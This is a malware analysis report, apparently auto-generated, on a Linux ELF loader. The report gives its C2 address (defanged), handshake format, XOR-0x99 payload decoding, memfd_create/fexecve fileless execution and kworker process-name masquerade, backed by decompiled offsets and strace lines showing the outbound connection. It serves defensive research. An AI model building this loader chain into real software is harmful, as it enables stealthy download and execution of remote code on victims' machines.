---
title: "Malware Sample Analysis: Linux/MemfdLoader.TCP (ELF · elf · e2554ab0)"
published: 2026-11-28
draft: false
description: "Malicious (low confidence): Linux/MemfdLoader.TCP · loader/downloader · difficulty easy · dynamic sandbox + static decompilation"
tags: ["loader","downloader","ELF"]
behaviors: ["loader","downloader"]
formats: ["ELF"]
verdict: "恶意"
confidence: "低"
analysisMethod: "Dynamic sandbox analysis (Linux sample) + static decompilation"
category: "恶意样本日报"
lang: "en"
translationOf: "2026-11-28-Linux-MemfdLoader.TCP-e2554ab0"
---

> [!WARNING]
> **Verdict: malicious** · family **Linux/MemfdLoader.TCP** (disputed) · confidence **low**
> 
> Aliases: Kworker memfd loader, linux_i386_tcp stager, l32 XOR-0x99 memfd loader
> 
> Decompiled main and real execution inside an isolated instance corroborate each other: on startup the program first probes the /tmp/log_de.log single-instance marker, then repeatedly opens raw TCP connections to the hardcoded 140.150.236[.]191:8000 (during execution, connect was observed returning ENETUNREACH with retries every 10 seconds); after the connection succeeds it sends the "l32 " architecture tag, port and host identifier, XORs the received data byte by byte with 0x99 into an anonymous memory file created by memfd_create, and finally fexecve-executes the remote payload with "[kworker/0:2]" as the process name. The entire chain is designed only to download and stealthily execute remote code, with no legitimate business function, so it is judged malicious.

## At a glance

| Item | Content |
|:--|:--|
| Family | **Linux/MemfdLoader.TCP** · aliases Kworker memfd loader, linux_i386_tcp stager, l32 XOR-0x99 memfd loader · _disputed_ |
| Confidence | **low** |
| Behavior class | loader · downloader |
| Difficulty | easy |
| First seen | 2026-11-27 02:18:22 |
| Analysis method | Dynamic sandbox analysis (Linux sample) + static decompilation |
| Source | [MalwareBazaar](https://bazaar.abuse.ch/sample/e2554ab0a47ef97f13d527641bc087441181e52ba7b8db1dee5176cd1aacfe30/) |

## Attack chain

<svg viewBox="0 0 720 302" width="100%" role="img" aria-label="attack chain overview" xmlns="http://www.w3.org/2000/svg" style="font-family:inherit;font-size:13px;line-height:1.2">
<defs><marker id="acArrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse"><path d="M0,0 L10,5 L0,10 z" fill="currentColor" fill-opacity="0.55"/></marker></defs>
<line x1="26" y1="34" x2="26" y2="234" stroke="currentColor" stroke-opacity="0.22" stroke-width="2"/>
<circle cx="26" cy="34" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="34" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="39" fill="currentColor" font-weight="600" font-size="13.5">Check single-instance marker</text>
<text x="470" y="39" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1480</text>
<rect x="586" y="23" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="38" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
<circle cx="26" cy="84" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="84" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="89" fill="currentColor" font-weight="600" font-size="13.5">Loop-connect to hardcoded C2</text>
<text x="470" y="89" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1095</text>
<rect x="586" y="73" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="88" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
<circle cx="26" cy="134" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="139" fill="currentColor" font-weight="600" font-size="13.5">Send arch-tag handshake</text>
<text x="470" y="139" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1095</text>
<text x="613" y="138" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">Static</text>
<circle cx="26" cy="184" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="184" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="189" fill="currentColor" font-weight="600" font-size="13.5">Resolve address with fallback</text>
<text x="470" y="189" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1095</text>
<rect x="586" y="173" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="188" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
<circle cx="26" cy="234" r="7" fill="currentColor" fill-opacity="0.55"/>
<text x="56" y="239" fill="currentColor" font-weight="600" font-size="13.5">Create anonymous memfd</text>
<text x="470" y="239" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1620</text>
<text x="613" y="238" fill="currentColor" fill-opacity="0.45" font-size="11.5" text-anchor="middle">Static</text>
</svg>

## Sample identification

| Item | Value |
|:--|:--|
| SHA-256 | `e2554ab0a47ef97f13d527641bc087441181e52ba7b8db1dee5176cd1aacfe30` |
| MD5 | _Not recorded_ |
| Size | 6,968 bytes (6.8 KB) |
| Type | ELF · `elf` |

## Behavior analysis

**7** behaviors in total, each backed by evidence; **4** are available statically and **3** were obtained through dynamic analysis.

### 1. Check the single-instance marker

`T1480` · confidence **high** · dynamic

The entry point first accesses /tmp/log_de.log (F_OK) and exits directly with exit(0) if the file exists; during execution the file was absent, so the program continued, an execution guard that limits repeated runs/avoids repeated analysis.

> **Evidence**: main @0x80486b0; 0x80486d7 call access, argument "/tmp/log_de.log" @0x8048a60; 0x80486e8 branch call exit; runtime strace: access("/tmp/log_de.log", F_OK) = -1 ENOENT
> 
> **Source**: `ev-000001` · `ev-000002` · `ev-000011`

### 2. Loop-connect to the hardcoded C2

`T1095` · confidence **high** · dynamic

It resolves the built-in IPv4 address 140.150.236[.]191 into sockaddr_in with port 8000; after creating the socket it sets TCP_SYNCNT=10 and loops on connect, retrying indefinitely with sleep(10) on failure; during execution both observed connects returned ENETUNREACH.

> **Evidence**: 0x8048763 socket(AF_INET,SOCK_STREAM,0); 0x8048790 setsockopt(3,SOL_TCP,TCP_SYNCNT,[10],4); 0x804879d connect(3,{htons(8000),140.150.236[.]191},16); strace: connect -1 ENETUNREACH + clock_nanosleep(10s) retry
> 
> **Source**: `ev-000002` · `ev-000016` · `ev-000017` · `ev-000018`

### 3. Send the architecture-tag handshake

`T1095` · confidence **high** · static

After the connection is established it sends in order a 6-byte "l32 " architecture tag, a 2-byte network-order port 0x1f40 (8000) and a 32-byte host identifier buffer, registering the victim's architecture and callback parameters with the server.

> **Evidence**: 0x80487c1 send(fd,"l32 " @0x8048a70,6,0); 0x80487e9 send(fd,&port,2,0); 0x80487f7 send(fd,hostbuf,0x20,0)
> 
> **Source**: `ev-000001` · `ev-000002`

### 4. Resolve the address with fallback

`T1095` · confidence **high** · dynamic

For the built-in address it first calls gethostbyname and falls back to inet_addr when that returns empty, ensuring a connection address is still obtained when domain resolution is unavailable; during execution it was seen triggering glibc to read /etc/host.conf and /etc/resolv.conf.

> **Evidence**: 0x8048729 call gethostbyname; 0x804873f call inet_addr; strace: openat("/etc/host.conf"), openat("/etc/resolv.conf")
> 
> **Source**: `ev-000002` · `ev-000012` · `ev-000015`

### 5. Create an anonymous memory file

`T1620` · confidence **high** · static

It creates an anonymous memory file named "a" via syscall(0x164) (i386 memfd_create) as the payload carrier, generating no executable file on disk.

> **Evidence**: 0x804880b call syscall, stack args 0x164 / name "a" @0x8048a77 / flags 0
> 
> **Source**: `ev-000001` · `ev-000002`

### 6. XOR-decrypt and write the payload

`T1140` · confidence **high** · static

Each data chunk received by recv is XORed byte by byte with 0x99 and then written to the memfd until the peer closes the connection, forming a single-byte streaming obfuscated transfer.

> **Evidence**: 0x8048832 call recv(fd,buf,0x1000,0); 0x8048846 xor byte ptr [edx+ecx],0x99; 0x8048859 call write(memfd,buf,n)
> 
> **Source**: `ev-000002`

### 7. Execute masquerading as a kernel thread

`T1036.005` · confidence **high** · static

After receiving the payload it closes the socket, writes realpath(argv[0]) into the CWD environment variable, then executes the memfd with fexecve, setting argv[0] to "[kworker/0:2]" to masquerade as a kernel worker thread, achieving fileless execution.

> **Evidence**: 0x804887e call realpath; 0x804889e call setenv("CWD" @0x8048a79); 0x80488c8 call fexecve, argv first entry "[kworker/0:2]" @0x8048a7d
> 
> **Source**: `ev-000001` · `ev-000002`


## IOC (defanged)

### Network

:::caution
**Pending dynamic verification**: the addresses above come from static analysis; no successful connection or session was observed under the analysis environment's network isolation, and the real C2's responses and delivered content remain unknown.
:::

| Type | Value | Port | Role | Evidence source | Dynamic observation |
|:--|:--|--:|:--|:--|:--|
| tcp | `140.150.236[.]191` | 8000 | c2 | static | ⏳ not observed |

### Host

**Dropped paths**

- `/tmp/log_de.log`

### Configuration

| Key | Value | Required | Evidence source |
|:--|:--|:--|:--|
| `c2_hosts` | `140.150.236[.]191` | yes | static |
| `c2_port` | `8000` | yes | static |
| `c2_protocol_handshake` | `raw TCP; first packet 6-byte "l32 " + 2-byte network-order port 0x1f40 + 32-byte host identifier buffer` | yes | static |
| `payload_transport_encoding` | `byte-by-byte XOR 0x99` | yes | static |
| `exec_method` | `memfd_create("a") receives the payload then fexecve executes it, never touching disk` | yes | static |
| `argv0_masquerade` | `[kworker/0:2]` | yes | static |
| `env_injected` | `CWD=realpath(argv[0])` | no | static |
| `single_instance_marker` | `/tmp/log_de.log (only checked for existence, no creation logic seen)` | yes | static |
| `arch_tag` | `l32 (32-bit little-endian architecture tag)` | yes | static |

## Do not misinterpret

:::important
The following conclusions are **easy to misinterpret**; keep them in mind when citing this report.

- Do not claim the sample created /tmp/log_de.log: decompilation shows it only checks whether the file exists, with no creation or write logic found.
- Do not claim 140.150.236[.]191 is confirmed as an online, usable C2: only ENETUNREACH connection attempts were observed in the isolated network, with no successful session or delivered payload.
- Do not call it ransomware or a miner: the sample contains no file encryption, key management or pool/mining logic, and the only encoding operation is a single-byte XOR 0x99.
:::

## Analysis method and limitations

| Item | Content |
|:--|:--|
| Analysis method | Dynamic sandbox analysis (Linux sample) + static decompilation |
| Unpacking | no |

**Limitations and pending verification**

1. The isolated environment has no network; only connect attempts returning ENETUNREACH with retries every 10 seconds were observed, no C2 session or delivered payload was obtained, and the XOR-decrypted stage2 content is unknown; both C2 and payload are treated as statically recoverable and marked pending dynamic confirmation.
2. The protocol fields ("l32 ", 2-byte port, 32-byte host identifier, XOR 0x99) come from decompilation and strings, not from successful session traffic.
3. The family attribution lacks vendor engine, signature or YARA corroboration and rests only on behavioral consistency with the known linux_<arch>_tcp template; it is a candidate naming with low confidence.
4. Whether memfd_create + fexecve can execute successfully depends on whether the target kernel allows executing anonymous memory files, and this could not be verified without a C2-delivered payload.
5. The actual purpose of the single-instance marker /tmp/log_de.log (whether it is created by a second stage) cannot be confirmed.

## Evidence index

<details>
<summary>Expand 7 tool evidence entries</summary>

| Evidence ID | Tool | Summary |
|:--|:--|:--|
| `ev-000001` | string extraction | Extracted 119 ASCII strings, hitting /tmp/log_de.log, "l32 ", CWD, [kworker/0:2], 140.150.236[.]191, linux_i386_tcp.c |
| `ev-000002` | decompile.function | Decompiled main @0x80486b0, recovering the full chain of access check, connect/setsockopt/send handshake, syscall(0x164) memfd_create, XOR 0x99 write and fexecve("[kworker/0:2]") |
| `ev-000003` | dyn.exec | Real execution in an isolated instance: no stdout, continuously connects to 140.150.236[.]191:8000 and retries, terminated on timeout (exit=124) |
| `ev-000011` | dyn.trace.strace | access("/tmp/log_de.log", F_OK) = -1 ENOENT, confirming the single-instance marker check was executed |
| `ev-000016` | dyn.trace.strace | socket(AF_INET, SOCK_STREAM, IPPROTO_IP) = 3 |
| `ev-000017` | dyn.trace.strace | connect(3, {AF_INET, htons(8000), inet_addr("140.150.236[.]191")}) = -1 ENETUNREACH |
| `ev-000018` | dyn.trace.strace | The second connect was still ENETUNREACH, with clock_nanosleep(10s) in between, proving the failure-retry loop |

</details>

---

_The sample in this report is not public; IOCs have been defanged; for security research only._
